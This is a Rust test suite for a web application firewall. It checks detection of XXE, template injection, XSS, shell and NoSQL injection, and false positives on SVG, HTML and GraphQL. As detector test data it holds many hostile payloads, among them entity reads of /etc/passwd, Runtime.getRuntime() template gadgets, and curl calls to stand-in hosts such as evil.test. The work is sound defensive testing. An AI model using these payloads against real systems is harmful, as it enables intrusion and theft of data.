use haldir_core::{
    WafConfig, WafFindingKind, WafRequestView, inspect_request, is_probeable_script_path,
};
use proptest::prelude::*;

/// Inspects the largest prefix the policy allows, so that long inputs reach the detectors.
fn waf() -> WafConfig {
    WafConfig { enabled: true, inspect_post_body_bytes: 65_536, ..WafConfig::default() }
}

fn post(content_type: &str, body: &[u8]) -> Option<WafFindingKind> {
    let req = WafRequestView {
        method: "POST",
        path: "/api/content",
        query: None,
        headers: &[("Content-Type", content_type)],
        body: Some(body),
        is_http10: false,
    };
    inspect_request(&waf(), &req).map(|f| f.kind)
}

fn xml(body: &str) -> Option<WafFindingKind> {
    post("application/xml", body.as_bytes())
}

fn json_string(text: &str) -> Option<WafFindingKind> {
    post("application/json", serde_json::json!({ "content": text }).to_string().as_bytes())
}

fn query(q: &str) -> Option<WafFindingKind> {
    let req = WafRequestView {
        method: "GET", path: "/search", query: Some(q), headers: &[], body: None, is_http10: false,
    };
    inspect_request(&waf(), &req).map(|f| f.kind)
}

const SVG_11: &str = r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><path d="M0 0h10v10z"/></svg>"#;

#[test]
fn standard_document_types_are_not_xxe() {
    assert_eq!(xml(SVG_11), None, "SVG 1.1 file");
    let upload = format!(
        "--b\r\nContent-Disposition: form-data; name=\"logo\"; filename=\"logo.svg\"\r\nContent-Type: image/svg+xml\r\n\r\n{SVG_11}\r\n--b--\r\n"
    );
    assert_eq!(post("multipart/form-data; boundary=b", upload.as_bytes()), None, "SVG 1.1 upload");
    for page in [
        r#"<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd"><html xmlns="http://www.w3.org/1999/xhtml"><body>Hi</body></html>"#,
        r#"<!DOCTYPE HTML PUBLIC '-//W3C//DTD HTML 4.01//EN' 'https://www.w3.org/TR/html4/strict.dtd'><html><body>Hi</body></html>"#,
        r#"<!DOCTYPE html><html><head><style>body{font-family:-apple-system,sans-serif}</style><link rel="stylesheet" href="https://fonts.example/css"></head><body>Hi</body></html>"#,
        r#"<!doctype html><html><head><title>Public notices</title><link rel="icon" href="https://cdn.example/i.png"></head><body>Hi</body></html>"#,
        // An internal subset that declares elements only, and text about the public system after it.
        r#"<!DOCTYPE note [<!ELEMENT note (#PCDATA)>]><note>The public system is at https://example.com/</note>"#,
    ] {
        assert_eq!(json_string(page), None, "{page}");
        assert_eq!(post("text/html", page.as_bytes()), None, "{page}");
    }
}

#[test]
fn foreign_document_types_stay_xxe() {
    for doc in [
        r#"<!DOCTYPE r SYSTEM "http://198.51.100.1/x.dtd"><r/>"#,
        r#"<!DOCTYPE r PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org.evil.test/x.dtd"><r/>"#,
        r#"<!DOCTYPE r PUBLIC "http://www.w3.org/x" "http://198.51.100.1/x.dtd"><r/>"#,
        r#"<!DOCTYPE r PUBLIC ">" "http://198.51.100.1/x.dtd"><r/>"#,
        r#"<!DOCTYPE r SYSTEM "http://198.51.100.1/x.dtd" [<!ELEMENT r ANY>]><r/>"#,
        r#"<!DOCTYPE r SYSTEM "file:///etc/passwd"><r/>"#,
        // A second document type in the text, a commented one first, or one with an open quote.
        r#"<!--<!DOCTYPE a>--><!DOCTYPE r SYSTEM "http://198.51.100.1/x.dtd"><r/>"#,
        r#"<!--<!DOCTYPE a [ -->  <!DOCTYPE r SYSTEM "http://198.51.100.1/x.dtd"><r/>"#,
        r#"<!--<!DOCTYPE a " --><!DOCTYPE r SYSTEM "http://198.51.100.1/x.dtd"><r/>"#,
        // Entities inside the subset, also after text that looks like its end.
        r#"<!DOCTYPE r [<!ENTITY a "b">]><r>&a;</r>"#,
        r#"<!DOCTYPE r [<!-- ]> --><!ENTITY a "b">]><r>&a;</r>"#,
        r#"<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [<!ENTITY a "b">]><svg/>"#,
    ] {
        assert_eq!(xml(doc), Some(WafFindingKind::SyntacticXxe), "{doc}");
    }
}

#[test]
fn every_entity_declaration_is_examined() {
    let pad = "x".repeat(520);
    for doc in [
        format!(r#"<!DOCTYPE r [<!--{pad}--><!ENTITY a "b"><!--{pad}--><!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>"#),
        // Without the document type, so that only the entity rule can match.
        format!(r#"<!ENTITY a "b"><!--{pad}--><!ENTITY x SYSTEM "file:///etc/passwd">"#),
        format!(r#"<!ENTITY a "b>c"><!--{pad}--><!ENTITY % x PUBLIC "p" "x.dtd">"#),
        format!(r#"<!ENTITY x{}SYSTEM "x.dtd">"#, " ".repeat(520)),
        format!(r#"<r><!-- <xi:include/> {pad} --><xi:include href="file:///etc/passwd"/></r>"#),
    ] {
        assert_eq!(xml(&doc), Some(WafFindingKind::SyntacticXxe), "{doc}");
    }
    // A harmless declaration no longer borrows words from the text that follows it.
    assert_eq!(xml(r#"<!ENTITY a "b"><p>The public system</p>"#), None);
}

#[test]
fn padding_does_not_hide_a_payload_from_its_delimiter() {
    let pad = "A".repeat(520);
    for q in [
        format!("q={{{{'{pad}' and config.__class__.__init__}}}}"),
        format!("q=${{'{pad}'.concat(T(java.lang.Runtime).getRuntime())}}"),
        // The closing delimiter lies beyond the inspected bytes.
        format!("q={{{{config.__class__.__init__('{}')}}}}", "A".repeat(9_000)),
        // An earlier opening that is text or part of a comment covers the one that runs.
        format!("q={{{{ {pad} {{{{7*7}}}}"),
        format!("q={{# {{% #}}{pad}{{% import 'os' as o %}}"),
        "q={# {{ #}{{7*7}}".to_owned(),
    ] {
        assert_eq!(query(&q), Some(WafFindingKind::SyntacticSsti), "{q}");
    }
}

/// Template engines skip strings and nested brackets when they look for the end of an expression.
#[test]
fn a_closing_delimiter_inside_an_expression_does_not_end_it() {
    for payload in [
        "{{'}}' and config.__class__}}",
        "{{\"}}\" ~ cycler.__init__.__globals__}}",
        "{{'it\\'s }}' ~ config.__class__}}",
        "{{ {'a':{}}.__class__ }}",
        "{% set x = '%}' ~ config.__class__ %}",
        "{% if '%}' and config.__class__ %}x{% endif %}",
        "${'}' + T(java.lang.Runtime).getRuntime()}",
        "#{'}' + system('id')}",
        "{{name}} {{'}}'|attr('x')}}",
        // In SpEL and in raw strings of FreeMarker a backslash is an ordinary character.
        r"#{'\' + '}' + T(java.lang.Runtime).getRuntime()}",
        r"${'}' + '\' + '}' + T(java.lang.Runtime).getRuntime()}",
        r#"${r"\" + "}" + "freemarker.template.utility.Execute"?new()("id")}"#,
        // Ruby and JavaScript also have strings in backticks.
        "#{`echo }` + system('id')}",
        "it's {{'}}' and config.__class__}}",
        // An earlier opening that is a comment, and one inside the string.
        "{# {{ #}{{'}}' and config.__class__}}",
        "{# {{ #}{{'{{}}' ~ config.__class__}}",
        &format!("{{{{'}}}}{}' and config.__class__}}}}", "A".repeat(900)),
    ] {
        assert_eq!(json_string(payload), Some(WafFindingKind::SyntacticSsti), "{payload}");
    }
    for text in [
        "{{ user's }} wrote about __class__ and it's fine",
        "{{'}}'}} then __class__ in prose",
        "{{ {'a':{}} }} then __class__ in prose",
        "Hi {{ first_name }}, don't miss {{ offer }}: read about __init__",
        "${don't} and __init__",
        r"C:\{{ user's }} wrote about __class__ and it's fine",
        "{{ name }} and `__init__` and {{ `other }}",
        "{{ \"unclosed }} __class__ is a Python attribute",
    ] {
        assert_eq!(json_string(text), None, "{text}");
    }
    for unit in ["{{'\\'}}", "{{'}}", "{{\"}}{{'}}", "{{ { }} ", "{{ {", "${'}", "${{} "] {
        // A gadget in front of the openings makes the detector read each of them to its end.
        let flood = format!("__class__ {}", unit.repeat(65_000 / unit.len()));
        for payload in ["", "{{'}}' and config.__class__}}"] {
            let body = format!("{flood}{payload}");
            let started = std::time::Instant::now();
            let found = post("text/plain", body.as_bytes());
            assert!(started.elapsed().as_secs() < 5, "{unit:?} took {:?}", started.elapsed());
            if !payload.is_empty() {
                assert_eq!(found, Some(WafFindingKind::SyntacticSsti), "{unit:?} hides the payload");
            }
        }
    }
}

/// One request may hold 64 KiB, and each of its decodings is read. Openings that overlap must not
/// make a detector search the text between them once for each.
#[test]
fn overlapping_openings_cost_no_more_than_other_text() {
    let text = "Lorem ipsum dolor sit amet. ".repeat(2_000);
    let cost = |start: &str, end: &str| {
        let q = format!(r"q=system( \ %252525{start} {text}{end}");
        (0..3).map(|_| {
            let started = std::time::Instant::now();
            assert_eq!(query(&q), None, "{start:?}");
            started.elapsed()
        }).min().unwrap()
    };
    let plain = cost("{{ name }}", "");
    for (start, end) in [
        // 16 expressions, each of them as long as the text.
        (format!("{}'}}}}'", "{{ ".repeat(16)), " }}".repeat(17)),
        (format!("{}'}}'", "${ ".repeat(16)), " }".repeat(17)),
    ] {
        let hostile = cost(&start, &end);
        assert!(hostile < plain * 3, "{start:?}: {hostile:?}, plain text {plain:?}");
    }
}

#[test]
fn padding_does_not_hide_an_attribute_or_a_command() {
    let q = format!("q=<img alt=\"{}\" src=x onerror=alert(1)>", "A".repeat(520));
    assert_eq!(query(&q), Some(WafFindingKind::SyntacticXss), "{q}");
    let q = format!("q=$(curl http://198.51.100.1/{})", "A".repeat(260));
    assert_eq!(query(&q), Some(WafFindingKind::SyntacticShell), "{q}");
    for open in ["q=`", "q=127.0.0.1`", "q=` ", "q=127.0.0.1` "] {
        let q = format!("{open}curl http://198.51.100.1/{}`", "A".repeat(260));
        assert_eq!(query(&q), Some(WafFindingKind::SyntacticShell), "{q}");
    }
}

#[test]
fn long_text_with_open_delimiters_is_not_a_payload() {
    let prose = "Most people think the important part is the closing word of a post. ".repeat(12);
    for text in [
        format!("{{% {prose}"),
        format!("{{% {prose} %}}"),
        format!("{{{{ {prose}}}}}"),
        format!("${{ 3*4 {prose}"),
        // Markdown fences and a backtick used as an accent or a foot mark.
        format!("```python\nvalue = compute()\n{prose}\n```"),
        format!("La novita` Ruby {prose}"),
        format!("size 6` find {prose}"),
        format!("a <b {prose} on the web>"),
    ] {
        assert_eq!(json_string(&text), None, "{text}");
    }
}

#[test]
fn nosql_membership_negation_and_type_operators_are_detected() {
    assert_eq!(post("text/plain", b"macro_rules! mods { ($(mod $mod:ident;)+) => { let got = match $mod::One::$cons(n1) {"), None);
    for q in [
        "password[$in][]=x", "password[$type]=string", "password[$not][$type]=int",
        "password[%24type]=2", "filter={\"$in\":[\"a\"]}", "filter={\"$not\":{\"a\":1}}",
        "password[$ne]=x", "password[$mod][]=1&password[$mod][]=0", "password[$size]=8", "a[$bitsAllClear]=0", "$jsonSchema[type]=object",
        "filter={\"$mod\":[1,0]}", "a[$all][]=x", "pipeline={\"$lookup\":{\"from\":\"users\"}}",
    ] {
        assert_eq!(query(q), Some(WafFindingKind::SyntacticNosqli), "{q}");
    }
    assert_eq!(
        post("application/json", br#"{"user":"admin","password":{"$in":["a","b"]}}"#),
        Some(WafFindingKind::SyntacticNosqli)
    );
    // `$type` is an ordinary key in .NET type names and in the AT Protocol.
    for body in [
        r#"{"$type":"MyApp.Order, MyApp","id":1}"#,
        r#"{"$type":"app.bsky.feed.post","text":"hello"}"#,
    ] {
        assert_eq!(post("application/json", body.as_bytes()), None, "{body}");
        assert_eq!(query(&format!("data={body}")), None, "{body}");
    }
    for q in ["price[in]=1", "tags[]=in", "a[type]=b", "note=costs $in total", "q[$typeahead]=x"] {
        assert_eq!(query(q), None, "{q}");
    }
}

#[test]
fn nosql_detection_survives_repeated_brackets_and_operators() {
    let brackets = "[".repeat(8_000);
    assert_eq!(query(&format!("${brackets}=x")), None);
    assert_eq!(query(&format!("a{brackets}$ne]=x")), Some(WafFindingKind::SyntacticNosqli));
    assert_eq!(query(&format!("a{}[$ne]=x", "[]".repeat(3_000))), Some(WafFindingKind::SyntacticNosqli));

    let blanks = " ".repeat(32_000);
    let bare = format!("{{{}{blanks}", "$ne".repeat(8_000));
    let quoted = format!("{{{}{blanks}", "\"$ne\"".repeat(6_000));
    for (text, found) in [(&bare, None), (&quoted, None)] {
        assert_eq!(post("text/plain", text.as_bytes()), found);
    }
    for tail in [r#" "$ne" : 1}"#, " $ne : 1}"] {
        let text = format!("{bare}{tail}");
        assert_eq!(post("text/plain", text.as_bytes()), Some(WafFindingKind::SyntacticNosqli), "{tail}");
    }
}

#[test]
fn wordpress_editor_script_is_not_a_script_probe() {
    assert!(!is_probeable_script_path("/wp-includes/js/tinymce/wp-tinymce.php?c=1&ver=49110", None));
    assert!(is_probeable_script_path("/wp-includes/js/tinymce/loader.php", None));
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(1024))]

    /// Whatever harmless markup comes first, an external entity or document type is reported.
    #[test]
    fn external_declarations_are_found_behind_any_harmless_prefix(
        prefix in prop::collection::vec(
            prop::sample::select(vec![
                "<!--", "-->", "<!DOCTYPE a>", "<!DOCTYPE a [", "]>", "<!ENTITY a \"b\">", "<r>", "'", "\"",
                ">", " ", "x", "<!ELEMENT r ANY>", "<!doctype", "<!entity",
            ]),
            0..12,
        ),
        pad in 0usize..700,
        entity in any::<bool>(),
    ) {
        let payload = if entity {
            r#"<!ENTITY x SYSTEM "file:///etc/passwd">"#
        } else {
            r#"<!DOCTYPE r SYSTEM "http://198.51.100.1/x.dtd">"#
        };
        let doc = format!("<r>{}{}{payload}", prefix.concat(), "y".repeat(pad));
        prop_assert_eq!(xml(&doc), Some(WafFindingKind::SyntacticXxe), "{}", doc);
    }
}

#[test]
fn graphql_variables_named_like_operators_are_not_an_injection() {
    for document in [
        "query Products($first: Int!, $where: ProductWhereInput) { products(first: $first, where: $where) { id name } }",
        "query P(\n  $first: Int!\n  $in: [ID!]\n) { products(first: $first, ids: $in) { id } }",
    ] {
        let body = serde_json::json!({ "query": document, "variables": { "first": 24 } }).to_string();
        assert_eq!(post("application/json", body.as_bytes()), None, "{document}");
    }
    assert_eq!(query("query=query+P($first:Int!,+$where:W){products(first:$first,where:$where){id}}"), None);
    // The form this rule is for stays detected.
    assert_eq!(query("filter={a:1, $where: 'return true'}"), Some(WafFindingKind::SyntacticNosqli));
}

#[test]
fn graphql_declarations_are_told_from_operators_wherever_they_stand() {
    let pad = "x".repeat(200);
    for document in [
        // Default values, directives, lists and a line for each variable.
        "query P($where: W = {status: \"new\", in: [1, 2]}, $in: [ID!]! = [], $not: Boolean) { a }",
        "query P($regex: String @deprecated $or: [W] $exists: Boolean!) { a }",
        "query P(\n\t$where: ProductWhereInput\n\t$first: Int\n) { products(where: $where, first: $first) { id } }",
        "mutation M($in : UpdateInput !) { update(input: {a: [$in], b: 1}) { id } }",
        "subscription S($where: orders_bool_exp!) { orders(where: $where) { id } }",
    ] {
        let body = serde_json::json!({ "query": document, "variables": { "where": { "id": 1 } } }).to_string();
        assert_eq!(post("application/json", body.as_bytes()), None, "{document}");
        assert_eq!(post("application/graphql", document.as_bytes()), None, "{document}");
        // Cut off by the limit, so that the text of the JSON is read as well.
        let cut = format!("{}{}", body.strip_suffix('}').unwrap(), format_args!(",\"x\":\"{pad}"));
        assert_eq!(post("application/json", cut.as_bytes()), None, "{cut}");
        let upload = format!(
            "--b\r\nContent-Disposition: form-data; name=\"operations\"\r\n\r\n{body}\r\n--b--\r\n"
        );
        assert_eq!(post("multipart/form-data; boundary=b", upload.as_bytes()), None, "{upload}");
    }
}

/// A round bracket in front of an operator hides it only if it is a declaration in GraphQL.
#[test]
fn a_bracket_does_not_hide_an_operator() {
    for text in [
        "{a:\"(\", $where: 'return true'}",
        "{a:\"(\", $where: \"return true\"}",
        "{a:\"(\", $where: function() { return true; }}",
        "{a:\"(\", $where: this.a == 1}",
        "{a:'(', $ne: null}",
        "{a:'(', $ne: undefined, b:1}",
        "{a:'(', $gt: 0}",
        "{a:'(', $gt: ''}",
        "{a:'(', $exists: true}",
        "{a:'(', $in: [null, 1]}",
        "{a:'(', $in: ['a']}",
        "{a:'(', $not: /x/}",
        "{a:'(', $not: {$gt: 1}}",
        "{a:'(', $gt: new Date(0)}",
        "{a:'(', $gt: ObjectId(0)}",
        "{a:'(', \"$ne\": x}",
        "{a:(1), $ne: x}",
        "{(a:[1), $ne: x}",
        "(first: {a: 1, $ne: x})",
        "{$ne: x}",
    ] {
        assert_eq!(post("text/plain", text.as_bytes()), Some(WafFindingKind::SyntacticNosqli), "{text}");
    }
    // More open brackets than are counted, and closing ones without an opening.
    for text in ["(".repeat(200) + "{$ne: x}", ")".repeat(200) + "{$ne: x}", "(".repeat(200) + &")".repeat(100) + ", {$ne: 1}"] {
        assert_eq!(post("text/plain", text.as_bytes()), Some(WafFindingKind::SyntacticNosqli), "{text}");
    }
}

/// Apollo and similar clients print a query over several lines, and nearly every one asks for `id`.
#[test]
fn a_graphql_document_with_a_field_on_each_line_holds_no_command() {
    for document in [
        "query P {\n  products {\n    id\n    name\n  }\n}",
        "{\n  products {\n    id\n    name\n  }\n}",
        "query P($first: Int = 24, $where: W = {status: \"new; or not\"}) {\r\n  products(first: $first, where: $where) {\r\n    id\r\n    name\r\n  }\r\n}\r\n",
        "# The shop's products & more; see the wiki\nquery P @cached(ttl: 60) {\n  products {\n    # its key\n    id # is stable\n    name\n  }\n}",
        "mutation M($input: UpdateInput!) {\n  update(input: $input) {\n    item {\n      name\n      id\n    }\n  }\n}",
        "subscription S {\n  orders {\n    id\n  }\n}",
        "query P {\n  node(id: \"a\\\"b\") {\n    ... on Product {\n      id\n    }\n  }\n}\n\nfragment F on Product {\n  id\n  name\n}",
        "fragment F on Product {\n  id\n}\nquery P {\n  products {\n    ...F\n  }\n}",
        // Cut off by the limit of the inspection.
        "query P {\n  products {\n    id",
    ] {
        let body = serde_json::json!({ "query": document, "variables": { "first": 24 } }).to_string();
        assert_eq!(post("application/json", body.as_bytes()), None, "{document}");
        assert_eq!(post("application/graphql", document.as_bytes()), None, "{document}");
        let encoded: String = document.bytes().map(|b| format!("%{b:02X}")).collect();
        assert_eq!(query(&format!("query={encoded}")), None, "{document}");
        let batch = format!("--b\r\nContent-Disposition: form-data; name=\"operations\"\r\n\r\n[{body}]\r\n--b--\r\n");
        assert_eq!(post("multipart/form-data; boundary=b", batch.as_bytes()), None, "{document}");
    }
}

#[test]
fn a_long_list_of_fields_is_read_once() {
    let document = format!("{{a{{{}", "\nid".repeat(20_000));
    assert_eq!(post("application/graphql", document.as_bytes()), None);
}

/// Only `id` alone on a line of a selection is a field. Whoever dresses a command as GraphQL finds the
/// rest of the shell as closed as before.
#[test]
fn a_command_dressed_as_graphql_is_still_found() {
    for text in [
        // No selection is open here.
        "x\nid\n",
        "query\nid\n",
        "{\nid\n}",
        "query P {\nid\n}",
        "query P { a { b } }\nid\n",
        "fragment F on P { a }\nid\n",
        "query P(\nid\n) { a }",
        "queryx P {\n a {\nid\n}}",
        "x {\n a {\nid\n}}",
        "} query P {\n a {\nid\n}}",
        // What stands in front is no GraphQL.
        "';query P {\n a {\nid\n}}",
        "query P {\n a; b {\nid\n}}",
        "query P {\n a | b {\nid\n}}",
        "query P {\n a && b {\nid\n}}",
        "query P {\n a -x {\nid\n}}",
        "query P {\n a > /tmp/x {\nid\n}}",
        "query P {\n a $x {\nid\n}}",
        "query P {\n a 'b' {\nid\n}}",
        "query P {\n a \"b\n {\nid\n}}",
        // Other separators and arguments.
        "query P {\n a {\n b;id\n}}",
        "query P {\n a {\n b|id\n}}",
        "query P {\n a {\nid;ls\n}}",
        "query P {\n a {\nid|nc x\n}}",
        "query P {\n a {\nid -u\n}}",
        "query P {\n a {\nid > /tmp/x\n}}",
        // Other commands.
        "query P {\n a {\n id\n whoami\n}}",
        "query P {\n a {\n id\n uname -a\n}}",
        "query P {\n a {\n id\n cat /etc/passwd\n}}",
        "query P {\n a {\n id\n curl http://evil.test/x\n}}",
        "query P {\n a {\n id\n /bin/sh\n}}",
        "query P {\n a {\n id\n bash -i\n}}",
        "query P {\n a(b: \"$(id)\") {\n id\n}}",
        "query P {\n a(b: \"`id`\") {\n id\n}}",
        "query P {\n a {\n id\n}}\nid\n",
        "query P {\n a {\n id\n}}; id",
    ] {
        assert_eq!(post("text/plain", text.as_bytes()), Some(WafFindingKind::SyntacticShell), "{text:?}");
        assert_eq!(json_string(text), Some(WafFindingKind::SyntacticShell), "{text:?}");
    }
}

/// `os` is a module only as a whole word: `macros` has it at its end.
#[test]
fn a_template_that_imports_macros_does_not_import_a_module() {
    let kind = |text: &str| post("text/plain", text.as_bytes());
    for clean in [
        r#"{% import "macros.html" as macros %}"#,
        r#"{% from "forms/macros.html" import input, textarea %}"#,
        r#"{%- import 'photos.html' as photos -%}"#,
        r#"{% import "positions.html" as pos %}"#,
        r#"{% from "forms.html" import os_table %}"#,
    ] {
        assert_eq!(kind(clean), None, "{clean}");
    }
    for attack in [
        "{% import os %}", "{%import os%}", "{% import OS %}", "{% import os.path %}", "{% import sys,os %}", "{% import os as macros %}",
        "{% from os import popen %}", "{% import \"macros.html\" as macros %}{% import os %}", "{% macros %} {% import os %}",
        "{% import macros, os %}", "{% import posix %}", "{% from posix import popen %}", "{% import _posixsubprocess %}",
    ] {
        assert_eq!(kind(attack), Some(WafFindingKind::SyntacticSsti), "{attack}");
    }
}

/// So many fields are read one by one, and the names of those behind them all the same.
#[test]
fn operators_behind_many_fields_are_found_by_their_names() {
    let form = |body: &str| post("application/x-www-form-urlencoded", body.as_bytes());
    for count in [0, 1, 254, 255, 256, 257, 300, 700] {
        for field in ["a[]=1&", "a%5B%5D=1&"] {
            let list = field.repeat(count);
            for attack in ["user[$ne]=1", "user%5B%24ne%5D=1", "user[%2524ne]=1&b=2", "user[$ne]", "x=1&$where=1"] {
                assert_eq!(form(&format!("{list}{attack}")), Some(WafFindingKind::SyntacticNosqli), "{count} {attack}");
                assert_eq!(query(&format!("{list}{attack}")), Some(WafFindingKind::SyntacticNosqli), "{count} {attack}");
            }
            for clean in ["user[ne]=1", "price[$]=5", "note=user[$ne] is an operator", "$filter=name&$top=5"] {
                assert_eq!(form(&format!("{list}{clean}")), None, "{count} {clean}");
            }
        }
    }
    let many = "a[$x]=1&".repeat(1_000);
    let started = std::time::Instant::now();
    assert_eq!(form(&many), None);
    assert!(started.elapsed().as_secs() < 5, "{:?}", started.elapsed());
}
